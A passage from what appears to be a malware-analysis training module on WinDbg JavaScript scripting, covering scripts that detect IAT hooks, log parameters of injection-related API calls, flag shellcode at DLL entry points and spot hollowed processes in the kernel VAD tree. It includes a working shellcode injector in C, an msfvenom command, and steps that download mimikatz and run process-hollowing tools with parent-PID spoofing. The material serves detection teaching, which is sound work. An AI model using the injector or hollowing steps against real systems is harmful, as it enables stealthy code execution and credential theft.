Once we launch the sample from WinDbg and hit `g`, a message box will appear infinitely:

![Popup message titled "Hooked" with text "VirtualAlloc Hooked" and an "OK" button. Background shows a list of loaded DLLs.](images/module-300-057.png)

To stop the program and let the debugger take control, click `Break` in the `Home` tab of the WinDbg menu or press `Alt+Del`.

The following script detects hooks in the import table of the debugged process. It begins by creating a map of all exported functions from all loaded modules to their respective addresses. It then examines the import table of the first module, focusing specifically on the `Kernel32.dll` imports. For each imported function, it compares the expected address (from the export map) with the actual address in the import table. If the addresses match, the function is considered unhooked. If they differ, the script assumes that a hook has been placed on the function and logs the redirection address:

```js
"use strict";

const log = x => host.diagnostics.debugLog(`${x}\n`);

const execute = x => host.namespace.Debugger.Utility.Control.ExecuteCommand(x);
function GetSymbolFromAddress(x) { return execute(`.printf "%y", ${x.toString(16)}`).First(); }

function initializeScript() {
    log("Hooks finding script initialized !");
    return [new host.apiVersionSupport(1, 9)];
}

function invokeScript() {
    
    var functionMap = {};

    for (var dll of host.currentProcess.Modules) {            
            
            for (var func of dll.Contents.Exports) {
        
                functionMap[func.Name] = func.CodeAddress;   
            }
    }

    let firstModuleContents = host.currentProcess.Modules.First().Contents;

    for (var dll of firstModuleContents.Imports) {

        if(dll.ModuleName == "KERNEL32.dll") {
            for (var importedfunc of dll.Functions) {
                
                if (functionMap[importedfunc.ImportName.toString()] == importedfunc.BoundFunctionAddress) {
                
                    log("[*] " + importedfunc.ImportName + " is not hooked");
                
                } else {

                    log("[X] " + importedfunc.ImportName + " redirects to -> " + GetSymbolFromAddress(importedfunc.BoundFunctionAddress));
                } 
            }
        }
    }
}
```

From the script's output, we observe that among the legitimate hooks redirecting execution flow to functions within `Kernel32.dll`, there is a suspicious hook: the `VirtualAlloc` function is being redirected to an internal function, indicating potential malicious activity.

```shell
0:000> .scriptrun C:\Tools\windbg-module\javascript\IATHooksFinder.js

Hooks finding script initialized !
JavaScript script successfully loaded from 'C:\Tools\windbg-module\javascript\IATHooksFinder.js'

[X] VirtualAlloc redirects to -> iathooker!ILT+945(?_hVirtualAllocYAPEAXPEAX_KKKZ) (00007ff7`684e13b6)
[*] VirtualProtect is not hooked
[*] GetModuleHandleW is not hooked
[*] IsDebuggerPresent is not hooked
[*] RaiseException is not hooked
[*] MultiByteToWideChar is not hooked
[*] GetProcAddress is not hooked
[*] FreeLibrary is not hooked
[*] WideCharToMultiByte is not hooked
[X] RtlCaptureContext redirects to -> KERNEL32!RtlCaptureContext (00007ffd`9a2b4a00)
[X] RtlLookupFunctionEntry redirects to -> KERNEL32!RtlLookupFunctionEntryStub (00007ffd`9a2ad630)
[X] RtlVirtualUnwind redirects to -> KERNEL32!RtlVirtualUnwindStub (00007ffd`9a291010)
<SNIP>
```

Let's examine the import table of the sample with `!dh`:

```shell
0:000> !dh -i iathooker

  _IMAGE_IMPORT_DESCRIPTOR 00007ff7ee803470
    KERNEL32.dll
      00007FF7EE803000 Import Address Table
      00007FF7EE8034E8 Import Name Table
                     0 time date stamp
                     0 Index of first forwarder reference

       00007FF7EE7F13B6  5FF VirtualAlloc
       00007FFCD909BFB0  605 VirtualProtect
       00007FFCD909D470  295 GetModuleHandleW
       00007FFCD90A04F0  3A0 IsDebuggerPresent
	   <SNIP>
	   
```

By disassembling this address and displaying the branches using the `uf` command, we can indeed see that the execution flow calls `MessageBoxA` before recursively calling `VirtualAlloc`:

```shell
0:000> uf 00007FF7EE7F13B6

iathooker!_hVirtualAlloc:
    <SNIP>
15732480 00007ff7`ee7f2ac2 488d0d2e260100  lea     rcx,[iathooker!_NULL_IMPORT_DESCRIPTOR <PERF> (iathooker+0x250f7) (00007ff7`ee8050f7)]
15732480 00007ff7`ee7f2ac9 e8b1e8ffff      call    iathooker!ILT+890(__CheckForDebuggerJustMyCode) (00007ff7`ee7f137f)
15732480 00007ff7`ee7f2ace 90              nop
   23 00007ff7`ee7f2acf 4533c9          xor     r9d,r9d
   23 00007ff7`ee7f2ad2 4c8d05db920000  lea     r8,[iathooker!`string' (00007ff7`ee7fbdb4)]
   23 00007ff7`ee7f2ad9 488d15e0920000  lea     rdx,[iathooker!`string' (00007ff7`ee7fbdc0)]
   23 00007ff7`ee7f2ae0 33c9            xor     ecx,ecx
   23 00007ff7`ee7f2ae2 ff1578060100    call    qword ptr [iathooker!_imp_MessageBoxA (00007ff7`ee803160)]
    <SNIP>
   25 00007ff7`ee7f2b05 ff15f5040100    call    qword ptr [iathooker!_imp_VirtualAlloc (00007ff7`ee803000)]
    <SNIP>

iathooker!ILT+945(?_hVirtualAllocYAPEAXPEAX_KKKZ):
00007ff7`ee7f13b6 e9e5160000      jmp     iathooker!_hVirtualAlloc (00007ff7`ee7f2aa0)  Branch
```

---

## Setting Callbacks on Breakpoints for Parameters Analysis

In the following example, we will demonstrate how to set up a callback to perform analysis actions each time a breakpoint is triggered, similar to what we did earlier in this module using `bp` to display function call parameters. Let's consider the following code, which is the local shellcode injector we've previously examined. The payload, in this case, is an XOR-encrypted shellcode generated with `msfvenom`, is designed to launch a calculator process upon execution:

```c
#include <stdio.h>
#include <windows.h>
#include <string.h>

void xorDecrypt(unsigned char* data, int length, const char* key) {
    int keyLength = strlen(key);
    for (int i = 0; i < length; i++) {
        data[i] = data[i] ^ key[i % keyLength];
    }
}

int main() {

    unsigned char buf[] = 
        "\x8a\x7b\xf1\x9d\xc5\...";

    int bufLength = sizeof(buf) - 1;
    xorDecrypt(buf, bufLength, "v3ry5tR0nGD3cr1pt10nK3y");

    void* exec = VirtualAlloc(0, bufLength, MEM_COMMIT, PAGE_EXECUTE_READWRITE);
    memcpy(exec, buf, bufLength);

    ((void(*)())exec)();
    
    return 0;
}

```

The shellcode can be generated with the following command:

```shell
msfvenom -p windows/x64/exec CMD=calc.exe -f c --encrypt xor --encrypt-key v3ry5tR0nGD3cr1pt10nK3y
```

The compiled sample is stored at the following location within the target (VM):

`C:\Tools\windbg-module\javascript\Scripting-Samples\calc-inject.exe`


What we aim to accomplish here is to intercept the calls that this program makes to a set of critical functions and retrieving their parameters when they are invoked.  

The following script sets breakpoints on `CreateProcessA`, `CreateProcessW`, `VirtualAlloc`, and other functions within the `kernelbase` module. When a breakpoint is triggered, the `callback` function logs the current instruction pointer (`RIP`) along with the values of the `RCX`, `RDX`, `R8`, and `R9` registers, which store the first four parameters of each called function [(according to the x64 calling convention)](https://learn.microsoft.com/en-us/cpp/build/x64-calling-convention?view=msvc-170#calling-convention-defaults). Additionally, it attempts to read and log strings from these register addresses.  

The `GetSymbolFromAddress` function retrieves the symbol information for the current `RIP`, while `readStr` attempts to read ASCII characters from memory at a given address. The script ensures that breakpoints are only set if they are not already present to prevent duplication.  

The command `bp.Command = 'dx @$scriptContents.callback(); g';` instructs the debugger to execute the `callback` function when the breakpoint is hit, logging the current function's parameter values and its address. The `g` command is then issued to resume process execution.

```js
"use strict";

const log = x => host.diagnostics.debugLog(`${x}\n`);
const execute = x => host.namespace.Debugger.Utility.Control.ExecuteCommand(x);

function GetSymbolFromAddress(x) { 
    return execute(`.printf "%y", ${x.toString(16)}`).First(); 
}

function readStr(x) {
    try {
        return " -> " + host.memory.readString(x);
    } catch (e) {
        return "";
    }
}

let i = 0; 

function callback() {
    
    var regs = host.currentThread.Registers.User;
    
    log("\n[" + i.toString() + "] " + GetSymbolFromAddress(regs.rip.toString(16)));

    log("\tRCX : " + regs.rcx.toString(16) + readStr(regs.rcx)
    + "\n\tRDX : " + regs.rdx.toString(16) + readStr(regs.rdx)
    + "\n\tR8 : " + regs.r8.toString(16) + readStr(regs.r8)
    + "\n\tR9 : " + regs.r9.toString(16) + readStr(regs.r9)
    + "\n\n");

    ++i;
}

function invokeScript() {

    let Control = host.namespace.Debugger.Utility.Control;
    let Regs = host.currentThread.Registers.User;
    let CurrentProcess = host.currentProcess;

     const criticalFunctions = [
        "CreateProcessA",
        "CreateProcessW",
        "VirtualAlloc",
        "VirtualAllocEx",
        "VirtualProtect",
        "VirtualProtectEx",
        "WriteProcessMemory",
    ];

    criticalFunctions.forEach(functionName => {
        let isBreakpointPresent = CurrentProcess.Debug.Breakpoints.Any(
            c => c.OffsetExpression.includes(`KERNELBASE!${functionName}`)
        );

        if (!isBreakpointPresent) {
            let bp = Control.SetBreakpointAtOffset(functionName, 0, 'KERNELBASE');
            bp.Command = 'dx @$scriptContents.callback(); g';
            log(`Breakpoint set at ${functionName}`);
        } else {
            log(`Breakpoint at ${functionName} already exists`);
        }
    });        
}
```

After running the script, we see that the breakpoints are properly set on the desired functions. We can verify this with `bl`:

```shell
0:000> .scriptrun C:\Tools\windbg-module\javascript\bps.js

JavaScript script successfully loaded from 'C:\Tools\windbg-module\javascript\bps.js'
Breakpoint set at CreateProcessA
Breakpoint set at CreateProcessW
Breakpoint set at VirtualAlloc
Breakpoint set at VirtualAllocEx
Breakpoint set at VirtualProtect
Breakpoint set at VirtualProtectEx
Breakpoint set at WriteProcessMemory


0:000> bl
     0 e Disable Clear  00007ffd`98740870     0001 (0001)  0:**** KERNELBASE!CreateProcessA "dx @$scriptContents.callback(); g"
     1 e Disable Clear  00007ffd`987407f0     0001 (0001)  0:**** KERNELBASE!CreateProcessW "dx @$scriptContents.callback(); g"
     2 e Disable Clear  00007ffd`98756710     0001 (0001)  0:**** KERNELBASE!VirtualAlloc "dx @$scriptContents.callback(); g"
     3 e Disable Clear  00007ffd`9876c1d0     0001 (0001)  0:**** KERNELBASE!VirtualAllocEx "dx @$scriptContents.callback(); g"
     4 e Disable Clear  00007ffd`9875c7c0     0001 (0001)  0:**** KERNELBASE!VirtualProtect "dx @$scriptContents.callback(); g"
     5 e Disable Clear  00007ffd`9876b910     0001 (0001)  0:**** KERNELBASE!VirtualProtectEx "dx @$scriptContents.callback(); g"
     6 e Disable Clear  00007ffd`98767270     0001 (0001)  0:**** KERNELBASE!WriteProcessMemory "dx @$scriptContents.callback(); g"
```

We then resume the program execution with `g` and see the call to our callback function each time a breakpoint is hit, allowing us to analyze the first four parameters of the functions:

```shell
0:000> g

<SNIP>

[1] KERNELBASE!VirtualAlloc (00007ffd`98756710)
    RCX : 0
    RDX : 115
    R8 : 1000
    R9 : 40             

[2] KERNELBASE!CreateProcessA (00007ffd`98740870)
    RCX : 0
    RDX : 1eb967a010b -> calc.exe
    R8 : 0
    R9 : 0
```

We can clearly see that the `CreateProcessA` call, which originates from the shellcode, indeed creates a `calc.exe` process by calling `CreateProcessA`, which explains the launch of the Calculator.

---

## Inspect DLLs Entry Points 

In the following example, we will use the sample `stomping.exe`. This sample employs a specific injection technique to execute shellcode, known as [Module Stomping](https://www.ired.team/offensive-security/code-injection-process-injection/modulestomping-dll-hollowing-shellcode-injection). This technique involves overwriting the entry point of a legitimate DLL with the payload's content, ensuring that the payload is executed when the DLL is loaded and run by the process. Once the shellcode is injected at the entry point and executed, it displays a `MessageBox`:

![Popup message titled "Say cheese" with a warning icon and text "Say cheese." Includes an "OK" button. Background shows hexadecimal data.](images/module-300-058.png)

A simple and effective pattern for detecting shellcodes in uncommon locations is to search for potential accesses to the offset `0x60` of the `GS` segment register. An access to `GS:[60h]` in the instruction sequence of a DLL's entry point is highly suspicious and serves as a strong indicator of shellcode presence at this location. The following script initializes a disassembler and iterates over each module, parsing its headers to locate the entry point address using PE structures. It then disassembles the instructions at that address, specifically checking for any instructions that reference the `gs:[60h]` memory location. If such an access is detected, the script logs the module name, entry point address, and the specific instruction responsible for the access. Additionally, the script limits the disassembly output to the first 10 instructions at each module's entry point:

<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0">The <code>host.evaluateExpression</code> function mimics the behavior of the <code>dx</code> command for expression evaluation within scripts. It allows you to evaluate a given expression or memory address and interpret it as a specific data type or structure.</p>
    </div>
</div>

```js
"use strict";

const log = x => host.diagnostics.debugLog(`${x}\n`);

const execute = x => host.namespace.Debugger.Utility.Control.ExecuteCommand(x);

function GetSymbolFromAddress(x) { 
    return execute(`.printf "%y", ${x.toString(16)}`).First(); 
}

function initializeScript()
{
    log("Hooks finding script initialized !");
    return [new host.apiVersionSupport(1, 9)];
}

function invokeScript()
{

    let CurrentProcess = host.currentProcess;

    var disassembler = host.namespace.Debugger.Utility.Code.CreateDisassembler();

    for (var dll of host.currentProcess.Modules) {

        let dosHeader = host.evaluateExpression(`(_IMAGE_DOS_HEADER*)0x${dll.BaseAddress.toString(16)}`);
        
        let ntHeaderAddress = dosHeader.address + dosHeader.e_lfanew;
        
        let ntHeader = host.evaluateExpression(`(_IMAGE_NT_HEADERS64*)0x${ntHeaderAddress.toString(16)}`);
        
        let optionalHeaderAddress = ntHeader.address + 0x018;
        
        let optionalHeader = host.evaluateExpression(`(_IMAGE_OPTIONAL_HEADER64*)0x${optionalHeaderAddress.toString(16)}`);
    
        let addressOfEntryPoint = dll.BaseAddress + optionalHeader.AddressOfEntryPoint;

        let i = 0;

        var disas = disassembler.DisassembleInstructions(addressOfEntryPoint);
        for (var instruction of disas) {
        
            if(instruction.toString().includes("gs:[60h]")) {
                log("\n[ " + dll.Symbols.Name + " ] : " + GetSymbolFromAddress(addressOfEntryPoint) + " -> " + addressOfEntryPoint.toString(16));
                log("[ ! ] Abnormal access to GS:60 in DLL entry point opcodes -> ( " + instruction + " )");
            }

            i++;
            if( i == 10 ) { break; }

        }
    }
}

```

Once the script is run, it detects that there is indeed an access to `GS:60` within a legitimate DLL that has been loaded by the process, namely `amsi.dll`:

```shell
0:018> .scriptrun C:\Tools\windbg-module\javascript\inspectEntryPoints.js

JavaScript script successfully loaded from 'C:\Tools\windbg-module\javascript\inspectEntryPoints.js'

[ amsi ] : amsi!DllMainCRTStartup (00007ffc`71e3e920) -> 7ffc71e3e920
[ ! ] Abnormal access to GS:60 in DLL entry point opcodes -> ( mov         rax,qword ptr gs:[60h] )
```

By examining the memory content at the entry point address, we can clearly see that the shellcode has indeed been injected there:

```shell
0:001> db 0x7ffc71e3e920

00007ffc`71e3e920  48 83 ec 38 65 48 8b 04-25 60 00 00 00 33 d2 48  H..8eH..%`...3.H
00007ffc`71e3e930  8b 48 18 48 8b 41 20 48-8b 08 48 8b 01 4c 8b 40  .H.H.A H..H..L.@
00007ffc`71e3e940  20 49 63 40 3c 42 8b 8c-00 88 00 00 00 49 03 c8   Ic@<B.......I..
00007ffc`71e3e950  44 8b 51 1c 8b 41 20 4d-03 d0 44 8b 59 24 49 03  D.Q..A M..D.Y$I.
<SNIP>
```


# Kernel Debugger Scripting - Hunting Hollowed Processes


## Introduction

In the previous sections, we gained an initial understanding of how to use JavaScript and how the language can be coupled with WinDbg to automate analysis tasks. So far, we've only seen examples for user-mode programs, but it's perfectly possible to script in kernel debugging mode. In the following section, we'll look at how to take advantage of some of the native Windows kernel structures to automate the process of finding processes that have performed a notable TTP, namely [Process Image Hollowing/Tampering](https://attack.mitre.org/techniques/T1055/012/).

Process Hollowing and its sub-techniques ([Process Doppelgänging](https://attack.mitre.org/techniques/T1055/013/), [Process Herpaderping](https://www.crowdstrike.com/en-us/blog/herpaderping-security-risk-or-unintended-behavior/), [Process Ghosting](https://www.elastic.co/blog/process-ghosting-a-new-executable-image-tampering-attack), [Transacted Hollowing](https://github.com/hasherezade/transacted_hollowing), etc.) are very effective techniques for deceiving the user's eye and making one process run under the guise of another. The techniques differ, but the principle is generally the same: `alter the image of a legitimate process and replace it with that of a malicious PE`. We will not cover these methods in detail, and we highly recommend going through their operating methods individually.

Although they operate almost invisibly in user mode, Process Hollowing techniques create irregularities in a critical structure of the Windows kernel: the `Virtual Address Descriptor (VAD) tree`. To understand these inconsistencies, we'll look at a concrete example of a hollowed process. Before jumping into the detection approaches, let's learn more about the VAD tree.

---

## The Virtual Address Descriptor (VAD) Tree

Essentially, the VAD (Virtual Address Descriptor) tree describes all the memory regions allocated to a process, along with their associated details. Each process maintains its own VAD tree. This structure also allows the kernel to manage and monitor the changes in memory regions that are dedicated to or allocated by a process over time.

Since this is a tree structure, it logically contains a root, and its address is provided by the `VadRoot` member of the `EPROCESS` structure. In the following example, we obtain the root of the VAD tree for a `powershell.exe` process:

```shell
2: kd> !process 0 0 powershell.exe

PROCESS ffff9f0b855f2080
    SessionId: 1  Cid: 1100    Peb: fd6c6e7000  ParentCid: 1858
    DirBase: 82bc9000  ObjectTable: ffffaf81b5ada740  HandleCount: 923.
    Image: powershell.exe


2: kd> dx ((_EPROCESS*)0xffff9f0b855f2080)->VadRoot

((_EPROCESS*)0xffff9f0b855f2080)->VadRoot                 [Type: _RTL_AVL_TREE]
    [+0x000] Root             : 0xffff9f0b865e1fb0 [Type: _RTL_BALANCED_NODE *]
```

The root is located at `0xffff9f0b865e1fb0`. The VAD tree is a self-balancing binary search tree of type [AVL](https://en.wikipedia.org/wiki/AVL_tree). This type of tree is represented by the `RTL_AVL_TREE` structure. The `!vad <VadRoot>` command is used to display the VAD tree of a process, starting from its root:

```shell
2: kd> !vad 0xffff9f0b865e1fb0

VAD             Level         Start             End              Commit
ffff9f0b865e1c90  6           7ffe0           7ffe0               1 Private      READONLY           
ffff9f0b865e1ce0  5           7ffed           7ffed               1 Private      READONLY           
ffff9f0b865e24b0  6         fd6c600         fd6c7ff              41 Private      READWRITE          
ffff9f0b865e25f0  4         fd6c800         fd6c87f              17 Private      READWRITE          
ffff9f0b7e8a4540  7         fd6c880         fd6c8ff               5 Private      READWRITE          
ffff9f0b814825b0  6         fd6c900         fd6c97f               8 Private      READWRITE          
ffff9f0b81484040  7         fd6c980         fd6c9ff               7 Private      READWRITE          
ffff9f0b85f982c0  5         fd6ca80         fd6caff               7 Private      READWRITE         

<SNIP>

ffff9f0b7d18ae80  6       7ff81cf20       7ff81cfd1               4 Mapped  Exe  EXECUTE_WRITECOPY  \Windows\System32\AppResolver.dll
ffff9f0b7d18ca00  3       7ff81d090       7ff81d09c               3 Mapped  Exe  EXECUTE_WRITECOPY  \Windows\System32\linkinfo.dll
ffff9f0b7d18c140  8       7ff8205a0       7ff8205ab               2 Mapped  Exe  EXECUTE_WRITECOPY  \Windows\System32\vcruntime140_1_clr0400.dll
ffff9f0b7d18ed00  7       7ff821cf0       7ff821d05               3 Mapped  Exe  EXECUTE_WRITECOPY  \Windows\System32\virtdisk.dll
ffff9f0b7d17d3c0  8       7ff8233b0       7ff8233d6               8 Mapped  Exe  EXECUTE_WRITECOPY  \Windows\System32\ncryptsslp.dll
ffff9f0b7d18cd20  6       7ff824ee0       7ff824f90               4 Mapped  Exe  EXECUTE_WRITECOPY  \Windows\System32\OneCoreCommonProxyStub.dll
ffff9f0b85f323c0  7       7ff8288c0       7ff8288d5               3 Mapped  Exe  EXECUTE_WRITECOPY  \Windows\System32\rtutils.dll
ffff9f0b7d18e8a0  8       7ff829680       7ff82993e              12 Mapped  Exe  EXECUTE_WRITECOPY  \Windows\System32\iertutil.dll

<SNIP>
```

As we can observe, the command returns all entries (or nodes) within the process's VAD tree, each of which represents a `Virtual Address Descriptor` (VAD) describing a specific memory region. The command also displays the entry's depth in the tree, the start and end `Virtual Page Numbers` (VPNs), the protection attributes assigned to the region, and, if the region is linked to a mapped image, the path to that image.

The structures that constitute the VAD tree are not officially documented by Microsoft, but they are relatively straightforward to interpret. Let's examine them more closely. Each VAD can be represented in one of two forms: `MMVAD` or `MMVAD_SHORT`. The `MMVAD` structure provides details such as pointers to the VAD's control structures and information about the management of the physical memory associated with this entry. On the other hand, `MMVAD_SHORT` includes information such as Virtual Page Numbers (VPNs) and region properties (e.g., protection flags, page size, type of VAD, etc.).

```shell
2: kd> dt _MMVAD ffff9f0b7d18b240

nt!_MMVAD
   +0x000 Core             : _MMVAD_SHORT
   +0x040 u2               : <unnamed-tag>
   +0x048 Subsection       : 0xffff9f0b`8095fd30 _SUBSECTION
   +0x050 FirstPrototypePte : 0xffffaf81`ae0908a0 _MMPTE
   +0x058 LastContiguousPte : 0xffffaf81`ae090b88 _MMPTE
   +0x060 ViewLinks        : _LIST_ENTRY [ 0xffff9f0b`7d03f1c0 - 0xffff9f0b`7d1a15a0 ]
   +0x070 VadsProcess      : 0xffff9f0b`855f2081 _EPROCESS
   +0x078 u4               : <unnamed-tag>
   +0x080 FileObject       : (null) 


2: kd> dt _MMVAD_SHORT  ffff9f0b7d18b240
nt!_MMVAD_SHORT
   +0x000 NextVad          : 0xffff9f0b`7d18d720 _MMVAD_SHORT
   +0x008 ExtraCreateInfo  : (null) 
   +0x000 VadNode          : _RTL_BALANCED_NODE
   +0x018 StartingVpn      : 0xff839620
   +0x01c EndingVpn        : 0xff83967d
   +0x020 StartingVpnHigh  : 0x7 ''
   +0x021 EndingVpnHigh    : 0x7 ''
   +0x022 CommitChargeHigh : 0 ''
   +0x023 SpareNT64VadUChar : 0 ''
   +0x024 ReferenceCount   : 0n0
   +0x028 PushLock         : _EX_PUSH_LOCK
   +0x030 u                : <unnamed-tag>
   +0x034 u1               : <unnamed-tag>
   +0x038 u5               : <unnamed-tag>

2: kd> dx -id 0,0,ffff9f0b862c50c0 -r1 (*((ntkrnlmp!_MMVAD_FLAGS *)0xffff9f0b7d18b270))
(*((ntkrnlmp!_MMVAD_FLAGS *)0xffff9f0b7d18b270))                 [Type: _MMVAD_FLAGS]
    [+0x000 ( 0: 0)] Lock             : 0x0 [Type: unsigned long]
    [+0x000 ( 1: 1)] LockContended    : 0x0 [Type: unsigned long]
    [+0x000 ( 2: 2)] DeleteInProgress : 0x0 [Type: unsigned long]
    [+0x000 ( 3: 3)] NoChange         : 0x0 [Type: unsigned long]
    [+0x000 ( 6: 4)] VadType          : 0x2 [Type: unsigned long]
    [+0x000 (11: 7)] Protection       : 0x7 [Type: unsigned long]
    [+0x000 (18:12)] PreferredNode    : 0x0 [Type: unsigned long]
    [+0x000 (20:19)] PageSize         : 0x0 [Type: unsigned long]
    [+0x000 (21:21)] PrivateMemory    : 0x0 [Type: unsigned long]
```

We're not going to get bogged down in these various structures, as only two members will be of interest to us for the rest of this section: the `StartingVpn` member in `MMVAD_SHORT`, and the `FilePointer` member in the `MMVAD->Subsection->ControlArea` structure. `FilePointer` will be a pointer to an object of type `FILE_OBJECT` for each region associated with a mapped image:

```shell
 kd> dx ((_MMVAD*)0xffff9f0b7d016800)->Subsection->ControlArea->FilePointer

   [+0x000] Object           : 0xffff9f0b8323397f [Type: void *]
    [+0x000 ( 3: 0)] RefCnt           : 0xf [Type: unsigned __int64]
    [+0x000] Value            : 0xffff9f0b8323397f [Type: unsigned __int64]
```

To retrieve the path of the image associated with the memory region, we nullify the least significant digit of the `FilePointer` value and interpret it as a pointer to a `FILE_OBJECT` structure. The `FileName` member of this structure will contain the path to the image:

```shell
2: kd> dx ((_FILE_OBJECT*)(0xffff9f0b8323397f & 0xFFFFFFFFFFFFFFF0))->FileName

    [+0x000] Length           : 0x6e [Type: unsigned short]
    [+0x002] MaximumLength    : 0x78 [Type: unsigned short]
    [+0x008] Buffer           : 0xffffaf81b0b17ad0 : "\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" [Type: wchar_t *]
```

In the example above, the VAD entry `0xffff9f0b7d016800` describes the region associated with a `powershell.exe` image.

Note also that `a Virtual Page Number (VPN) is a portion of a virtual address`, thus the VPN can be recovered with a simple bitwise operation. Here's how to retrieve the VPN of the 64-bit virtual address `0x7ff6a3e60000`:

```shell
2: kd> dx ((0x7ff6a3e60000 >> 12) & 0x0000000FFFFFFFFF),x

((0x7ff6a3e60000 >> 12) & 0x0000000FFFFFFFFF),x : 0xff6a3e60
```

Additionally, since VADs function as tree nodes, they can also be interpreted as `RTL_BALANCED_NODE` structures. This interpretation provides access to the addresses of the node's neighboring nodes (left and right children) within the balanced tree:

```shell
2: kd> dx ((_RTL_BALANCED_NODE*)0xffff9f0b85957620)

    [+0x000] Children         [Type: _RTL_BALANCED_NODE * [2]]
    [+0x000] Left             : 0xffff9f0b85957a80 [Type: _RTL_BALANCED_NODE *]
    [+0x008] Right            : 0xffff9f0b85956cc0 [Type: _RTL_BALANCED_NODE *]
    [+0x010 ( 0: 0)] Red              : 0x1 [Type: unsigned char]
    [+0x010 ( 1: 0)] Balance          : 0x3 [Type: unsigned char]
    [+0x010] ParentValue      : 0xffff9f0b85956c23 [Type: unsigned __int64]
```

---

## Process Hollowing

To demonstrate the irregularities introduced by Hollowing techniques in the VAD, let's begin with the most fundamental method: classic Process Hollowing. For this purpose, we'll use the [Start-Hollow.ps1 script from PowerShell-Suite](https://github.com/FuzzySecurity/PowerShell-Suite/blob/master/Start-Hollow.ps1) (by [@FuzzySecurity](https://github.com/FuzzySecurity/PowerShell-Suite)). First, we download the script and execute a hollowed instance of `mimikatz.exe` disguised as `notepad.exe`. The script also provides the capability to spoof the parent process ID (PPID):

<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0">Note: The <code>mimikatz.exe</code> executable and the <code>Start-Hollow.ps1</code> PowerShell module must be transfered to the target from the workstation.</p>
    </div>
</div>

```powershell
PS C:\htb> wget https://github.com/ParrotSec/mimikatz/raw/refs/heads/master/x64/mimikatz.exe -O mimikatz.exe
PS C:\htb> wget https://raw.githubusercontent.com/FuzzySecurity/PowerShell-Suite/refs/heads/master/Start-Hollow.ps1 -O Start-Hollow.ps1
PS C:\htb> . .\Start-Hollow.ps1
PS C:\htb> Start-Hollow -sponsor C:\Windows\System32\notepad.exe -Hollow .\mimikatz.exe -ParentPID 592 -Verbose
```

![Command prompt showing "Start-Hollow" command with notepad.exe and mimikatz.exe. Mimikatz 2.2.0 information displayed, including authors and contact details. Comments indicate successful operations.](images/module-300-060.png)

We don't see any instance of `mimikatz.exe` with System Informer, and only one instance of `notepad.exe` is present, which seems completely legitimate:

![System Informer window showing notepad.exe with PID 11032. File details include version 10.0.22621.3672 and image file path "C:\Windows\System32\notepad.exe."](images/module-300-059.png)

Let's inspect this strange `notepad.exe` process in WinDbg. First, get the address of its `EPROCESS` object:

```shell
2: kd> !process 0 0 notepad.exe

PROCESS ffff9f0b7db460c0
    SessionId: 1  Cid: 2b18    Peb: 8bd132e000  ParentCid: 0250
    DirBase: 4fbb2000  ObjectTable: ffffaf81b887acc0  HandleCount: 200.
    Image: notepad.exe
```

Next, let's retrieve the address of its VAD tree root:

```shell
2: kd> dx ((_EPROCESS*)0xffff9f0b7db460c0)->VadRoot

	[+0x000] Root             : 0xffff9f0b7e86b640 [Type: _RTL_BALANCED_NODE *]
```

Using the root address, we display the contents of its VAD tree. The VAD describing the `powershell.exe` image region indicates that the image starts at an address whose VPN is `7ff6a4000`:

```shell
2: kd> !vad 0xffff9f0b7e86b640

VAD             Level         Start             End              Commit
<SNIP>
ffff9f0b7d9b28e0  5       7ff6a4000       7ff6a4059               4 Mapped  Exe  EXECUTE_WRITECOPY  \Windows\System32\notepad.exe
<SNIP>
```

Let's take a look at what the PEB says about this base address. The PEB's `ImageBaseAddress` member also provides the start address of the process image in memory:

```shell
2: kd> .process 0xffff9f0b7db460c0

Implicit process is now ffff9f0b`7db460c0
WARNING: .cache forcedecodeuser is not enabled

2: kd> !peb
PEB at 0000008bd132e000
    InheritedAddressSpace:    No
    ReadImageFileExecOptions: No
    BeingDebugged:            No
    ImageBaseAddress:         0000000040000000
    <SNIP>
```

The anomaly is evident: the PEB indicates that the image starts at the address `0000000040000000`. Not only does this address not conform to the 64-bit user-mode addressing scheme for modules, but it also does not align with the information declared by the VAD. In reality, this address corresponds to the start of another memory region containing the PE image of `mimikatz.exe`, which results from the relocation performed by the `Start-Hollow.ps1` script on the legitimate `notepad.exe` image. The Virtual Page Number (VPN) for this region can also be observed within the VAD tree:

```shell
2: kd> !vad 0xffff9f0b7e86b640

VAD             Level         Start             End              Commit

ffff9f0b854adef0  6           40000           40132             307 Private      READWRITE          
```

---

## Transacted Hollowing

Let's look at a more recent hollowing method called [Transacted Hollowing](https://www.crowdstrike.com/en-us/blog/hijackloader-expands-techniques/#:~:text=Transacted%20Hollowing%C2%B2%20(Transacted%20Section/Doppelg%C3%A4nger%20%2B%20Hollowing)). A C implementation of the technique can be found on [@hasherezade](https://github.com/hasherezade)'s [transacted_hollowing](https://github.com/hasherezade/transacted_hollowing) repository, which is the one we're going to use:

<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0">Note: The <code>mimikatz.exe</code> executable and the <code>transacted_hollowing64.exe</code> executable must be transfered to the target from the workstation.</p>
    </div>
</div>

```powershell
PS C:\htb> wget https://github.com/hasherezade/transacted_hollowing/releases/download/1.0/transacted_hollowing.zip -O transacted_hollowing.zip
PS C:\htb> Expand-Archive .\transacted_hollowing.zip -DestinationPath .\transacted_hollowing
PS C:\htb> cd .\transacted_hollowing\
PS C:\htb\transacted_hollowing> .\transacted_hollowing64.exe .\mimikatz.exe

Created Process, PID: 12540
Mapped Base:    7ff760330000
Resuming, PID 12540
[+] Done!
```

Here, the hollowed victim process is `calc.exe`, with PID `12540`:

```shell
2: kd> !process 0n12540 0

Searching for Process with Cid == 30fc
PROCESS ffff9f0b862c50c0
    SessionId: 1  Cid: 30fc    Peb: 2345632000  ParentCid: 0f2c
    DirBase: 11f9a1000  ObjectTable: ffffaf81b8472380  HandleCount: 179.
    Image: calc.exe
```

This process's VAD tree states that `calc.exe` starts at an address whose VPN is `7ff716990`. There is also a very strange `.tmp` file mapped to the process memory starting at an address whose VPN is `7ff760330`:

```shell
2: kd> dx ((_EPROCESS*)0xffff9f0b862c50c0)->VadRoot

    [+0x000] Root             : 0xffff9f0b83bf5dd0 [Type: _RTL_BALANCED_NODE *]


2: kd> !vad 0xffff9f0b83bf5dd0

    ffff9f0b8309fef0  5       7ff716990       7ff71699a               1 Mapped  Exe  EXECUTE_WRITECOPY  \Windows\System32\calc.exe

    ffff9f0b7d1ad2a0  3       7ff760330       7ff760462              10 Mapped  Exe  EXECUTE_WRITECOPY  \Users\User\AppData\Local\Temp\THD8E0.tmp

